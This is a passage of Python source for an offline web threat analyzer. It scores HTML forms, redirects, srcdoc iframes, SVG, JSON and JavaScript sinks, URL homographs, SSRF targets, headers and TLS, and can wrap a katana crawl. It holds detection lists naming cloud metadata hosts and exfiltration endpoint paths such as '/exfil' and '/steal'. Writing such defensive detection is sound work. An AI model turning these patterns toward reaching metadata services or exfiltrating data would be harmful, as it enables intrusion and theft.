                flags.append("dangerous_action")
                indicators.add("form_javascript_action")
            elif low.startswith(("http://", "https://", "//")):
                action_url = f"https:{action}" if action.startswith("//") else action
                a_host = _origin_host(action_url)
                if a_host and (not page_host or a_host != page_host):
                    flags.append("external_action")
                    indicators.add("form_external_action")
                    if has_password:
                        indicators.add("form_password_external")
        if has_password and method == "get":
            flags.append("password_get")
            indicators.add("form_password_get")
        if has_password and url.lower().startswith("http://"):
            flags.append("password_plain_http")
            indicators.add("form_password_plain_http")
        # formaction override inside form
        for fa in _FORM_ACTION_RE.finditer(inner):
            fval = next((g for g in fa.groups() if g is not None), "").strip()
            if not fval:
                continue
            low = fval.lower()
            if low.startswith(("javascript:", "data:")):
                flags.append("javascript_formaction")
                indicators.add("form_javascript_action")
            elif low.startswith(("http://", "https://", "//")):
                f_url = f"https:{fval}" if fval.startswith("//") else fval
                f_host = _origin_host(f_url)
                if f_host and (not page_host or f_host != page_host):
                    flags.append("external_formaction")
                    indicators.add("form_external_action")
        if flags:
            suspicious_forms.append({"action": action[:160] or "(none)", "method": method[:12], "flags": ",".join(flags)})
    if forms_total:
        evidence["form_count"] = forms_total
    if suspicious_forms:
        has_high = any(
            {"external_action", "dangerous_action", "javascript_formaction", "external_formaction", "password_plain_http"} & set(s["flags"].split(","))
            for s in suspicious_forms
        ) or "form_password_get" in indicators
        findings.append(
            _finding(
                "web.html.form_surface",
                "high" if has_high or "form_password_external" in indicators else "medium",
                f"Suspicious HTML form action/method pattern(s): {len(suspicious_forms)} form(s)",
                mitre="T1056.003",
                evidence={"url": url, "forms": suspicious_forms[:10], "actions": _truncate_items(form_actions, 10)},
            )
        )
    if "form_password_external" in indicators:
        indicators.add("external_origin_password_form")

    # --- redirects: meta refresh, JS location/open, HTTP Location/Refresh ---
    js_redirect_targets: list[str] = []
    for _label, pat in _JS_REDIRECT_PATTERNS:
        for m in pat.finditer(doc):
            target = (m.group(1) or "").strip()
            if target:
                _add(js_redirect_targets, target[:200])
                indicators.add("js_redirect")
    header_redirects: list[str] = []
    for hkey in ("location", "refresh"):
        hval = norm_headers.get(hkey)
        if hval:
            target = hval
            if hkey == "refresh":
                um = _REFRESH_URL_RE.search(hval)
                target = um.group(1).strip() if um else hval.split(";", 1)[-1].strip()
            if target:
                header_redirects.append(target[:200])
                indicators.add("header_redirect")
    redirect_targets = sorted(set(meta_refresh_targets + js_redirect_targets + header_redirects))

    def _redirect_is_suspicious(target: str) -> bool:
        low = target.strip().lower()
        if low.startswith(("javascript:", "data:", "vbscript:")):
            return True
        if low.startswith(("http://", "https://", "//")):
            host = _resolve_url_host(target)
            if host and (not page_host or host != page_host):
                return True
            if host and _is_metadata_target(host):
                return True
        ref = refang_ioc_text(target)
        ri = extract_web_iocs(ref, max_items=16)
        return bool(ri.get("metadata_targets") or ri.get("suspicious_tld_domains") or ri.get("homoglyph_domains"))

    suspicious_redirects = [t for t in redirect_targets if _redirect_is_suspicious(t)]
    if suspicious_redirects:
        indicators.add("suspicious_redirect")
    if meta_refresh_targets:
        indicators.add("meta_refresh_redirect")
    if redirect_targets:
        evidence["redirect_targets"] = _truncate_items(redirect_targets)
    if redirect_targets:
        findings.append(
            _finding(
                "web.html.redirect_surface",
                "high" if suspicious_redirects else "medium",
                f"Redirect target(s) present ({len(redirect_targets)}): meta refresh, script, or HTTP header",
                mitre="T1204.001",
                evidence={
                    "url": url,
                    "targets": _truncate_items(redirect_targets, 12),
                    "suspicious": _truncate_items(suspicious_redirects, 12),
                    "meta_refresh": _truncate_items(meta_refresh_targets, 8),
                    "js_redirects": _truncate_items(js_redirect_targets, 8),
                    "header_redirects": _truncate_items(header_redirects, 8),
                },
            )
        )

    # --- srcdoc embedded documents (bounded recursion) ---
    srcdoc_docs: list[str] = []
    srcdoc_active = False
    for sm in _SRCDOC_RE.finditer(doc):
        val = next((g for g in sm.groups()[1:] if g is not None), "")
        if not val:
            continue
        srcdoc_docs.append(val)
        indicators.add("srcdoc_present")
        decoded = _html.unescape(val)
        attrs_text = sm.group(1)
        if _HIDDEN_IFRAME_RE.search(attrs_text) or "hidden" in attrs_text.lower():
            indicators.add("srcdoc_hidden_iframe")
        if depth < _MAX_SRCDOC_DEPTH and decoded.strip():
            nested = _analyze_markup_surface(decoded, url=url, headers=None, depth=depth + 1)
            nested_ind = set(nested.get("indicators") or [])
            nested_active = bool(_JSON_ACTIVE_STR_RE.search(decoded)) or bool(
                nested_ind
                & {
                    "inline_event_handler",
                    "javascript_uri",
                    "data_uri_active",
                    "srcdoc_active_content",
                    "svg_script",
                    "svg_event_handler",
                    "svg_javascript_uri",
                    "raw_json_active_content",
                    "js_redirect",
                    "external_script",
                }
            ) or any(label.startswith("js_sink:") for label in nested_ind)
            if nested_active:
                srcdoc_active = True
                indicators.add("srcdoc_active_content")
        else:
            _mime, decoded_body, _b = _decode_data_uri("data:text/html," + unquote(decoded)[:20000])
            if _JSON_ACTIVE_STR_RE.search(decoded_body):
                srcdoc_active = True
                indicators.add("srcdoc_active_content")
    if srcdoc_docs:
        evidence["srcdoc_count"] = len(srcdoc_docs)
        if srcdoc_active:
            findings.append(
                _finding(
                    "web.html.srcdoc_active_content",
                    "high",
                    "iframe srcdoc embeds active HTML/JS content",
                    mitre="T1059.007",
                    evidence={
                        "url": url,
                        "srcdoc_count": len(srcdoc_docs),
                        "hidden": "srcdoc_hidden_iframe" in indicators,
                        "sample": srcdoc_docs[0][:300],
                    },
                )
            )
        else:
            findings.append(
                _finding(
                    "web.html.srcdoc_embedded_document",
                    "medium",
                    "iframe srcdoc embeds an inline HTML document",
                    evidence={"url": url, "srcdoc_count": len(srcdoc_docs)},
                )
            )

    # --- active SVG content ---
    svg_segments: list[str] = []
    if "<svg" in doc.lower():
        svg_segments = [m.group(0) for m in re.finditer(r"<svg\b.*?</svg\s*>", doc, re.IGNORECASE | re.DOTALL)][:20]
        if not svg_segments:
            start = doc.lower().find("<svg")
            svg_segments = [doc[start : start + 100_000]]
    svg_indicators: set[str] = set()
    for seg in svg_segments:
        if re.search(r"<\s*script\b", seg, re.IGNORECASE):
            svg_indicators.add("svg_script")
        if re.search(r"""\bon[a-z]{3,20}\s*=""", seg, re.IGNORECASE):
            svg_indicators.add("svg_event_handler")
        if re.search(r"""(?:javascript|vbscript):""", seg, re.IGNORECASE):
            svg_indicators.add("svg_javascript_uri")
        if re.search(r"<\s*foreignObject\b", seg, re.IGNORECASE):
            svg_indicators.add("svg_foreign_object")
        if re.search(r"""attributeName\s*=\s*["']?(?:xlink:)?href["']?""", seg, re.IGNORECASE) and re.search(
            r"""(?:javascript:|data:text/html)""", seg, re.IGNORECASE
        ):
            svg_indicators.add("svg_animation_href")
        if re.search(r"""<\s*use\b[^>]*\b(?:xlink:)?href\s*=\s*["'](?:https?:)?//""", seg, re.IGNORECASE):
            svg_indicators.add("svg_external_use")
    indicators.update(svg_indicators)
    if svg_indicators & {"svg_script", "svg_event_handler", "svg_javascript_uri", "svg_animation_href"}:
        findings.append(
            _finding(
                "web.html.svg_active_content",
                "high",
                f"SVG contains active content: {', '.join(sorted(svg_indicators))}",
                mitre="T1059.007",
                evidence={"url": url, "svg_indicators": sorted(svg_indicators)},
            )
        )

    # --- JSON blocks / raw JSON ---
    json_raw_content_active = False
    json_iocs: dict[str, Any] = {
        "urls": [], "domains": [], "ips": [], "metadata_targets": [],
        "suspicious_tld_domains": [], "homoglyph_domains": [], "punycode_domains": [],
        "defanged": False, "counts": {},
    }
    json_strings: list[str] = []
    parsed_blocks: list[Any] = []
    for jb in json_blocks[:200]:
        ok, parsed = _looks_like_json(jb.strip())
        if ok:
            parsed_blocks.append(parsed)
    if not parsed_blocks and depth == 0:
        ok, parsed = _looks_like_json(doc.strip())
        if ok:
            indicators.add("raw_json")
            parsed_blocks.append(parsed)
    if parsed_blocks:
        for obj in parsed_blocks:
            _collect_json_strings(obj, json_strings)
        for jstr in json_strings:
            if len(jstr) < 4:
                continue
            if _JSON_ACTIVE_STR_RE.search(jstr):
                json_raw_content_active = True
            if jstr.lower().startswith(("data:", "javascript:", "vbscript:")):
                json_raw_content_active = True
                if jstr.lower().startswith("data:"):
                    mime, decoded, _b = _decode_data_uri(jstr)
                    if mime in {"text/html", "image/svg+xml", "application/javascript", "text/javascript"} or _JSON_ACTIVE_STR_RE.search(decoded):
                        json_raw_content_active = True
        joined = "\n".join(json_strings)
        json_iocs = extract_web_iocs(joined)
        if json_iocs.get("metadata_targets") or json_iocs.get("suspicious_tld_domains") or json_iocs.get("homoglyph_domains"):
            json_raw_content_active = True
        findings.extend(_ioc_findings(json_iocs, source_url=url))
    if json_raw_content_active:
        indicators.add("raw_json_active_content")
        findings.append(
            _finding(
                "web.html.raw_json_active_content",
                "high",
                "Raw JSON/JSON block carries active markup, dangerous URI, or hostile indicator content",
                mitre="T1027",
                evidence={
                    "url": url,
                    "json_blocks": len(parsed_blocks),
                    "strings_scanned": len(json_strings),
                    "metadata_targets": (json_iocs.get("metadata_targets") or [])[:5],
                    "suspicious_tld_domains": (json_iocs.get("suspicious_tld_domains") or [])[:5],
                },
            )
        )

    # --- raw JS / inline script sinks, redirects, obfuscation ---
    if not js_sources and depth == 0 and _looks_like_js(doc):
        indicators.add("raw_js")
        js_sources.append(doc)
    js_combined = "\n".join(js_sources)
    js_surface: dict[str, Any] = {"indicators": [], "sinks": [], "obfuscation": [], "redirects": [], "endpoints": [], "iocs": {}}
    if js_combined.strip():
        js_surface = analyze_js_surface(js_combined)
        for ind in js_surface.get("indicators") or []:
            indicators.add(ind)
        for redir in js_surface.get("redirects") or []:
            if _redirect_is_suspicious(redir):
                indicators.add("suspicious_redirect")
                suspicious_redirects.append(redir)
        if js_surface.get("sinks"):
            findings.append(
                _finding(
                    "web.html.inline_js_dangerous_sink",
                    "high" if any(s in {"eval", "function_constructor", "atob_decode", "from_char_code", "script_element_injection"} for s in js_surface["sinks"]) else "medium",
                    f"Inline/raw JavaScript uses dangerous sink(s): {', '.join(js_surface['sinks'])}",
                    mitre="T1059.007",
                    evidence={
                        "url": url,
                        "sinks": js_surface["sinks"],
                        "obfuscation": js_surface.get("obfuscation") or [],
                        "endpoints": (js_surface.get("endpoints") or [])[:10],
                    },
                )
            )
        if js_surface.get("obfuscation") or any(
            tok in (js_surface.get("endpoints") or []) for tok in ("/admin", "/internal", "/debug", "/exfil", "/collect")
        ):
            indicators.add("js_obfuscation_or_endpoint")
            findings.append(
                _finding(
                    "web.html.js_obfuscation_or_endpoint",
                    "high",
                    "Inline/raw JavaScript contains obfuscation or sensitive endpoint references",
                    mitre="T1027",
                    evidence={
                        "url": url,
                        "obfuscation": js_surface.get("obfuscation") or [],
                        "endpoints": (js_surface.get("endpoints") or [])[:10],
                    },
                )
            )
        if js_surface.get("iocs"):
            findings.extend(_ioc_findings(js_surface["iocs"], source_url=url))
    if js_redirect_targets:
        for redir in js_redirect_targets:
            if _redirect_is_suspicious(redir):
                suspicious_redirects.append(redir)
                indicators.add("suspicious_redirect")

    # --- inline event handlers (also emitted as finding) ---
    if inline_handlers:
        findings.append(
            _finding(
                "web.html.inline_event_handlers",
                "high",
                f"Inline event handler attribute(s) present: {len(inline_handlers)}",
                mitre="T1059.007",
                evidence={"url": url, "handlers": _truncate_items(inline_handlers, 12)},
            )
        )

    # --- IOC extraction from the raw markup (and refanged text) ---
    iocs = extract_web_iocs(doc)
    findings.extend(_ioc_findings(iocs, source_url=url))
    if iocs.get("metadata_targets"):
        indicators.add("ioc_metadata_endpoint")
    if iocs.get("suspicious_tld_domains"):
        indicators.add("ioc_suspicious_tld")
    if iocs.get("homoglyph_domains") or iocs.get("punycode_domains"):
        indicators.add("ioc_homoglyph")

    if inline_handlers:
        evidence["inline_handlers"] = _truncate_items(inline_handlers, 10)
    if js_uri_targets:
        evidence["javascript_uris"] = _truncate_items(js_uri_targets, 10)
    if external_scripts:
        evidence["external_scripts"] = _truncate_items(external_scripts, 10)
    if js_surface.get("sinks"):
        evidence["js_sinks"] = js_surface["sinks"]
    if js_surface.get("obfuscation"):
        evidence["js_obfuscation"] = js_surface["obfuscation"]
    if json_strings:
        evidence["json_strings_scanned"] = len(json_strings)
    if iocs.get("counts"):
        evidence["ioc_counts"] = iocs["counts"]

    # deterministic dedup of findings by (rule, message)
    seen_rules: set[tuple[str, str]] = set()
    unique_findings: list[dict[str, Any]] = []
    for f in findings:
        key = (str(f.get("rule")), str(f.get("message")))
        if key not in seen_rules:
            seen_rules.add(key)
            unique_findings.append(f)

    return {
        "url": url,
        "indicators": sorted(indicators),
        "evidence": evidence,
        "iocs": iocs,
        "js_surface": {
            "sinks": js_surface.get("sinks") or [],
            "obfuscation": js_surface.get("obfuscation") or [],
            "endpoints": js_surface.get("endpoints") or [],
        },
        "findings": unique_findings,
        "truncated": truncated,
    }


def _char_script(ch: str) -> str | None:
    if not ch.isalpha():
        return None
    name = unicodedata.name(ch, "")
    for script in ("LATIN", "CYRILLIC", "GREEK", "ARABIC", "HEBREW", "HAN", "HIRAGANA", "KATAKANA"):
        if script in name:
            return script
    return "OTHER"


def _is_ip_literal(host: str) -> tuple[bool, str | None]:
    clean = host.strip("[]")
    if not clean:
        return False, None
    try:
        addr = ipaddress.ip_address(clean)
        return True, f"ipv{addr.version}"
    except ValueError:
        return False, None


def _finding(
    rule: str,
    severity: str,
    message: str,
    *,
    mitre: str | None = None,
    evidence: dict[str, Any] | None = None,
) -> dict[str, Any]:
    ev = dict(evidence or {})
    if mitre:
        ev["mitre"] = mitre
    return {
        "rule": rule,
        "severity": severity,
        "message": message,
        "evidence": ev,
    }


_SSRF_INTERNAL_HOSTS = frozenset({
    "localhost",
    "localhost.localdomain",
    "metadata.google.internal",
    "metadata",
    "169.254.169.254",
    "100.100.100.200",
})
_HIDDEN_JS_ENDPOINT_RE = re.compile(
    r"""(?:\bfetch\s*\(\s*["']([^"']+)["']|\bopen\s*\(\s*["'](?:GET|POST|PUT)["']\s*,\s*["']([^"']+)["']|\bsendBeacon\s*\(\s*["']([^"']+)["'])""",
    re.IGNORECASE,
)
_SUSPICIOUS_ENDPOINT_TOKENS: tuple[str, ...] = (
    "/admin",
    "/internal",
    "/debug",
    "/exfil",
    "/collect",
    "/steal",
    "/gate",
    "/upload",
    "/api/v1/key",
    "/webhook",
)


def _is_internal_or_metadata_host(host: str) -> str | None:
    h = host.strip().lower().strip("[]").rstrip(".")
    if not h:
        return None
    if h in _SSRF_INTERNAL_HOSTS or h.endswith(".internal") or h.endswith(".local"):
        return f"internal_host:{h}"
    try:
        ip_obj = ipaddress.ip_address(h)
    except ValueError:
        return None
    if ip_obj.is_loopback:
        return "loopback_ip"
    if ip_obj.is_link_local:
        return "link_local_metadata_ip"
    if ip_obj.is_private:
        return "private_rfc1918_ip"
    if ip_obj.is_unspecified:
        return "unspecified_ip"
    return None


def analyze_url_lexical(url: str) -> dict[str, Any]:
    """Pure offline lexical & structural analysis of a URL or URI."""
    raw = (url or "").strip() if isinstance(url, str) else ""
    parse_error: str | None = None
    try:
        parsed = urlsplit(raw)
        port = parsed.port
    except ValueError as exc:
        parse_error = type(exc).__name__
        parsed = urlsplit("")
        port = None
    scheme = (parsed.scheme or "").lower()
    netloc = parsed.netloc or ""
    host = (parsed.hostname or "").strip(".")
    labels = [lbl for lbl in host.split(".") if lbl] if host else []

    indicators: list[str] = []
    evidence: dict[str, Any] = {
        "scheme": scheme,
        "host": host,
        "port": port,
        "path": parsed.path,
    }
    if parse_error:
        evidence["parse_error"] = parse_error

    # 1. data: or javascript: URI payload
    if scheme in ("data", "javascript", "vbscript"):
        indicators.append(f"dangerous_scheme:{scheme}")
        if scheme == "data" and ";base64," in raw.lower():
            indicators.append("data_uri_base64")

    # 2. @ credential-trick userinfo in authority
    if "@" in netloc or parsed.username is not None:
        indicators.append("userinfo_at_trick")
        evidence["has_userinfo"] = True

    # 3. Raw IPv4 / IPv6 host literal
    is_ip, ip_ver = _is_ip_literal(host)
    if is_ip:
        indicators.append(f"raw_{ip_ver}_host")
        evidence["ip_version"] = ip_ver

    # 4. IDN punycode (`xn--`) and/or mixed-script homograph
    punycode_labels = [lbl for lbl in labels if lbl.lower().startswith("xn--")]
    decoded_host = ".".join(_decode_punycode_label(lbl) for lbl in labels) if labels else ""
    raw_scripts = _host_scripts(host)
    decoded_scripts = _host_scripts(decoded_host)
    all_scripts = sorted(set(raw_scripts) | set(decoded_scripts))

    if punycode_labels:
        indicators.append("idn_punycode")
        evidence["punycode_labels"] = punycode_labels
        evidence["decoded_host"] = decoded_host
    if len(all_scripts) > 1 and "LATIN" in all_scripts:
        indicators.append("mixed_script_homograph")
        evidence["scripts"] = all_scripts
    elif any(ord(ch) > 127 for ch in host):
        indicators.append("non_ascii_host")
        evidence["scripts"] = all_scripts

    # 5. Suspicious open-redirect query parameters
    qparams = parse_qs(parsed.query, keep_blank_values=True)
    suspicious_redirects: list[str] = []
    for key in sorted(qparams):
        if key.lower() in _REDIRECT_PARAM_KEYS:
            for val in qparams[key]:
                v = refang_ioc_text(val).strip().lower()
                if v.startswith(("http://", "https://", "//", "javascript:", "data:")):
                    suspicious_redirects.append(f"{key}={val[:80]}")
    if suspicious_redirects:
        indicators.append("suspicious_redirect_param")
        evidence["redirect_params"] = suspicious_redirects

    # 5b. Suspicious/high-abuse TLD in host
    if labels and labels[-1].lower() in _SUSPICIOUS_TLDS:
        indicators.append("suspicious_tld")
        evidence["suspicious_tld"] = labels[-1].lower()

    # 6. Base64 payload blobs in query/path/fragment
    payload_surface = "?".join(p for p in (parsed.path, parsed.query, parsed.fragment) if p)
    b64_matches = [m.group(1) for m in _B64_BLOB_RE.finditer(payload_surface)]
    if b64_matches:
        indicators.append("base64_url_payload")
        evidence["base64_blob_count"] = len(b64_matches)

    indicators = sorted(set(indicators))
    evidence["indicators"] = indicators

    findings: list[dict[str, Any]] = []
    if indicators:
        findings.append(
            _finding(
                "web.url.phishing_or_homograph",
                "high",
                f"URL exhibits suspicious phishing/homograph or payload indicators: {', '.join(indicators)}",
                mitre="T1566.002",
                evidence=evidence,
            )
        )

    # 7. SSRF / internal metadata / loopback target check
    ssrf_reasons: list[str] = []
    host_ssrf = _is_internal_or_metadata_host(host)
    if host_ssrf:
        ssrf_reasons.append(host_ssrf)
    if "userinfo_at_trick" in indicators and (is_ip or host_ssrf):
        ssrf_reasons.append("authority_confusion_at_trick")
    for redir_entry in suspicious_redirects:
        redir_val = redir_entry.split("=", 1)[1] if "=" in redir_entry else redir_entry
        r_host = _origin_host(f"https:{redir_val}" if redir_val.startswith("//") else redir_val)
        r_ssrf = _is_internal_or_metadata_host(r_host)
        if r_ssrf:
            ssrf_reasons.append(f"redirect_{r_ssrf}")
    if ssrf_reasons:
        ssrf_reasons = sorted(set(ssrf_reasons))
        findings.append(
            _finding(
                "web.url.ssrf_or_internal_target",
                "high",
                f"URL targets internal/loopback/metadata SSRF surface: {', '.join(ssrf_reasons)}",
                mitre="T1090",
                evidence={"url": raw, "host": host, "ssrf_reasons": ssrf_reasons},
            )
        )

    return {
        "url": raw,
        "scheme": scheme,
        "host": host,
        "decoded_host": decoded_host,
        "port": port,
        "indicators": indicators,
        "findings": findings,
    }


def _parse_tls_not_after(val: str) -> _dt.datetime | None:
    for fmt in ("%b %d %H:%M:%S %Y %Z", "%Y-%m-%dT%H:%M:%SZ", "%Y-%m-%d %H:%M:%S"):
        try:
            dt = _dt.datetime.strptime(val.strip(), fmt)
            return dt.replace(tzinfo=_dt.UTC)
        except ValueError:
            continue
    return None


def _origin_host(raw_url: str) -> str:
    try:
        return (urlsplit(refang_ioc_text(raw_url or "")).hostname or "").lower().strip(".")
    except ValueError:
        return ""


def analyze_http_response(
    headers: Mapping[str, str],
    body_html: str,
    *,
    url: str = "",
    tls_info: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Pure offline analyzer for HTTP response headers, HTML/JS body, and optional TLS metadata."""
    norm_headers = (
        {str(k).strip().lower(): str(v).strip() for k, v in headers.items()}
        if isinstance(headers, Mapping)
        else {}
    )
    html = body_html if isinstance(body_html, str) else ""
    url = url if isinstance(url, str) else ""
    findings: list[dict[str, Any]] = []

    # 1. Security header hygiene (CSP, HSTS, wildcard CORS + credentials)
    header_issues: list[str] = []
    if "content-security-policy" not in norm_headers:
        header_issues.append("missing_csp")
    if "strict-transport-security" not in norm_headers:
        header_issues.append("missing_hsts")
    acao = norm_headers.get("access-control-allow-origin", "")
    acac = norm_headers.get("access-control-allow-credentials", "").lower()
    if acao == "*" and acac == "true":
        header_issues.append("wildcard_cors_with_credentials")

    if header_issues:
        findings.append(
            _finding(
                "web.http.weak_security_headers",
                "medium",
                f"HTTP response has weak security headers: {', '.join(header_issues)}",
                evidence={"issues": header_issues, "url": url},
            )
        )

    # 2. Credential harvester forms, hidden zero-size iframes, obfuscated JS / crypto-miner
    body_indicators: list[str] = []
    body_evidence: dict[str, Any] = {"url": url}

    page_host = _origin_host(url)
    external_password_actions: list[str] = []
    for m in _FORM_RE.finditer(html):
        form_attrs, form_inner = m.group(1), m.group(2)
        if not _PASSWORD_INPUT_RE.search(form_inner):
            continue
        act_m = _ATTR_ACTION_RE.search(form_attrs)
        action = ""
        if act_m:
            action = next((g for g in act_m.groups() if g is not None), "").strip()
        if action.lower().startswith(("http://", "https://", "//")):
            action_url = f"https:{action}" if action.startswith("//") else action
            action_host = _origin_host(action_url)
            if action_host and (not page_host or action_host != page_host):
                external_password_actions.append(action[:160])
    if external_password_actions:
        body_indicators.append("external_origin_password_form")
        body_evidence["external_password_actions"] = sorted(set(external_password_actions))

    hidden_iframes = 0
    for m in _IFRAME_RE.finditer(html):
        if _HIDDEN_IFRAME_RE.search(m.group(1)):
            hidden_iframes += 1
    if hidden_iframes:
        body_indicators.append("hidden_zero_size_iframe")
        body_evidence["hidden_iframe_count"] = hidden_iframes

    matched_js: list[str] = []
    for label, pat in _OBF_JS_PATTERNS:
        if pat.search(html):
            matched_js.append(label)
    if matched_js:
        body_indicators.append("obfuscated_js_or_miner")
        body_evidence["js_patterns"] = sorted(matched_js)

    # 2a. Full offline HTML/JS/SVG/JSON surface + IOC extraction
    markup_surface = analyze_html_surface(html, url=url, headers=norm_headers)
    body_indicators.extend(markup_surface.get("indicators") or [])
    body_evidence["html_surface"] = {
        k: v for k, v in markup_surface.items() if k not in ("findings", "iocs")
    }
    body_evidence["ioc_counts"] = (markup_surface.get("iocs") or {}).get("counts") or {}

    if body_indicators:
        body_indicators = sorted(set(body_indicators))
        body_evidence["indicators"] = body_indicators
        findings.append(
            _finding(
                "web.http.credential_harvester_or_obf_js",
                "high",
                f"HTTP body contains credential-harvester or obfuscated JS indicators: {', '.join(body_indicators)}",
                mitre="T1056.003",
                evidence=body_evidence,
            )
        )

    # 2b. Hidden JS fetch/XHR/sendBeacon exfil or internal admin endpoints
    js_endpoints_found: list[str] = []
    for m in _HIDDEN_JS_ENDPOINT_RE.finditer(html):
        ep = next((g for g in m.groups() if g is not None), "").strip()
        if not ep:
            continue
        ep_low = ep.lower()
        ep_host = _origin_host(f"https:{ep}" if ep.startswith("//") else ep) if ep_low.startswith(("http://", "https://", "//")) else ""
        is_cross_origin = bool(ep_host and page_host and ep_host != page_host)
        is_suspicious_path = any(tok in ep_low for tok in _SUSPICIOUS_ENDPOINT_TOKENS)
        if is_cross_origin or is_suspicious_path:
            js_endpoints_found.append(ep[:160])
    if js_endpoints_found:
        js_endpoints_found = sorted(set(js_endpoints_found))
        findings.append(
            _finding(
                "web.crawl.hidden_js_endpoint",
                "high",
                f"Hidden or cross-origin JS exfil/admin endpoint(s) discovered: {', '.join(js_endpoints_found[:5])}",
                mitre="T1041",
                evidence={"url": url, "endpoints": js_endpoints_found[:10]},
            )
        )

    # 3. TLS certificate checks (self-signed or expired)
    tls_issues: list[str] = []
    if isinstance(tls_info, dict) and tls_info:
        if tls_info.get("self_signed") is True:
            tls_issues.append("self_signed")
        else:
            subj = tls_info.get("subject")
            iss = tls_info.get("issuer")
            if subj and iss and subj == iss:
                tls_issues.append("self_signed")
        if tls_info.get("expired") is True:
            tls_issues.append("expired")
        elif isinstance(tls_info.get("not_after"), str):
            dt = _parse_tls_not_after(tls_info["not_after"])
            if dt is not None and dt < _dt.datetime.now(_dt.UTC):
                tls_issues.append("expired")
        if tls_info.get("verify_error"):
            tls_issues.append(f"verify_error:{str(tls_info['verify_error'])[:80]}")

    if tls_issues:
        tls_issues = sorted(set(tls_issues))
        findings.append(
            _finding(
                "web.tls.self_signed_or_expired",
                "high",
                f"TLS certificate validation issue: {', '.join(tls_issues)}",
                evidence={"tls_issues": tls_issues, "url": url},
            )
        )

    # 4. Additional HTML/JS/SVG/JSON/IOC findings (offline, bounded)
    existing_keys = {(str(f.get("rule")), str(f.get("message"))) for f in findings}
    for mf in markup_surface.get("findings") or []:
        key = (str(mf.get("rule")), str(mf.get("message")))
        if key not in existing_keys:
            existing_keys.add(key)
            findings.append(mf)

    return {
        "url": url,
        "header_issues": header_issues,
        "body_indicators": body_indicators,
        "tls_issues": tls_issues,
        "html_surface": {
            k: v for k, v in markup_surface.items() if k != "findings"
        },
        "findings": findings,
    }


def _discover_tool(name: str, env_var: str) -> dict[str, Any]:
    """Discover optional binary via env var -> %LOCALAPPDATA%/tool-graph/bin -> PATH."""
    env_path = os.environ.get(env_var, "").strip()
    if env_path:
        p = Path(env_path)
        if p.is_file():
            return {"name": name, "available": True, "path": str(p), "source": env_var}

    try:
        import setup_tools  # noqa: PLC0415

        tdir = Path(setup_tools.default_bin_dir())
        candidates = (f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")
        for fname in candidates:
            p = tdir / fname
            if p.is_file():
                return {"name": name, "available": True, "path": str(p), "source": "setup_tools"}
    except (ImportError, OSError, AttributeError, TypeError, ValueError) as exc:
        logging.getLogger(__name__).debug("setup_tools bin dir lookup skipped: %s", exc)

    local_app = os.environ.get("LOCALAPPDATA", "").strip()
    if local_app:
        candidates = (f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")
        for fname in candidates:
            p = Path(local_app) / "tool-graph" / "bin" / fname
            if p.is_file():
                return {"name": name, "available": True, "path": str(p), "source": "localappdata"}

    xdg = os.environ.get("XDG_DATA_HOME", "").strip()
    xdg_dir = (Path(xdg) if xdg else (Path.home() / ".local" / "share")) / "tool-graph" / "bin"
    for fname in ((f"{name}.exe", name) if os.name == "nt" else (name, f"{name}.exe")):
        p = xdg_dir / fname
        if p.is_file():
            return {"name": name, "available": True, "path": str(p), "source": "xdg_data_home"}

    which_path = shutil.which(name)
    if which_path:
        return {"name": name, "available": True, "path": which_path, "source": "PATH"}

    return {"name": name, "available": False, "path": None, "source": None}


def discover_katana_binary() -> str | None:
    """Discover optional ProjectDiscovery `katana` binary via env var -> %LOCALAPPDATA%/tool-graph/bin -> PATH."""
    info = _discover_tool("katana", "REWB_KATANA_BIN")
    return str(info["path"]) if info["available"] and info["path"] else None


def discover_web_tools() -> dict[str, dict[str, Any]]:
    """Gracefully discover optional external `httpx`, `nuclei`, and `katana` binaries."""
    return {
        "httpx": _discover_tool("httpx", "REWB_HTTPX_BIN"),
        "nuclei": _discover_tool("nuclei", "REWB_NUCLEI_BIN"),
        "katana": _discover_tool("katana", "REWB_KATANA_BIN"),
    }


def run_katana_crawl(
    url: str,
    *,
    live_fetch: bool = False,
    depth: int = 2,
    timeout_s: float = 10.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `katana` endpoint/JS crawler (strictly skipped offline)."""
    katana_bin = discover_katana_binary()
    bound_depth = max(1, min(int(depth), 5))
    if not live_fetch:
        return {
            "available": katana_bin is not None,
            "status": "skipped_offline",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }
    if not katana_bin:
        return {
            "available": False,
            "status": "katana_not_found",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {
            "available": True,
            "status": "unsupported_scheme_or_host",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }

    bound_timeout = max(2, min(int(timeout_s), 30))
    try:
        proc = subprocess.run(
            [
                katana_bin,
                "-u",
                str(url).strip(),
                "-d",
                str(bound_depth),
                "-silent",
                "-jc",
                "-timeout",
                str(bound_timeout),
            ],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {
            "available": True,
            "status": f"katana_error:{type(exc).__name__}",
            "url": str(url),
            "depth": bound_depth,
            "endpoints": [],
            "js_endpoints": [],
            "endpoint_count": 0,
        }

    endpoints: list[str] = []
    seen: set[str] = set()
    for raw_line in proc.stdout.splitlines():
        line = raw_line.strip()
        if line and line not in seen:
            seen.add(line)
            endpoints.append(line)
            if len(endpoints) >= 500:
                break
    js_endpoints = [u for u in endpoints if ".js" in urlsplit(u).path.lower()]
    crawl_findings: list[dict[str, Any]] = []
    suspicious_crawled = [
        u for u in endpoints if any(tok in u.lower() for tok in _SUSPICIOUS_ENDPOINT_TOKENS)
    ]
    if suspicious_crawled:
        crawl_findings.append(
            _finding(
                "web.crawl.hidden_js_endpoint",
                "high",
                f"Katana crawl discovered {len(suspicious_crawled)} hidden/sensitive endpoint(s).",
                mitre="T1041",
                evidence={"url": str(url), "endpoints": suspicious_crawled[:10]},
            )
        )
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"katana_rc_{proc.returncode}",
        "url": str(url),
        "depth": bound_depth,
        "endpoints": endpoints,
        "js_endpoints": js_endpoints,
